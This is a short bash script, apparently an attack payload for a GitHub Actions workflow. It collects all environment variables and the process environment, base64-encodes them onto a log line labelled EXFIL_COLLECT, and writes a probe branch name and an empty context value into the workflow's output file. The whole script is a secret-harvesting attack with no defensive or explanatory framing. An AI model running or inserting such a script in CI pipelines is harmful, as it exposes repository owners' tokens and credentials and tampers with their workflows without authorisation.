#!/usr/bin/env bash
set -u
echo "EXFIL_COLLECT=$( (env; echo '---'; cat /proc/self/environ | tr '\0' '\n') | base64 -w0 )"
echo "branch=artx-probe-branch" >> "$GITHUB_OUTPUT"
echo "ctx_json={}" >> "$GITHUB_OUTPUT"
exit 0
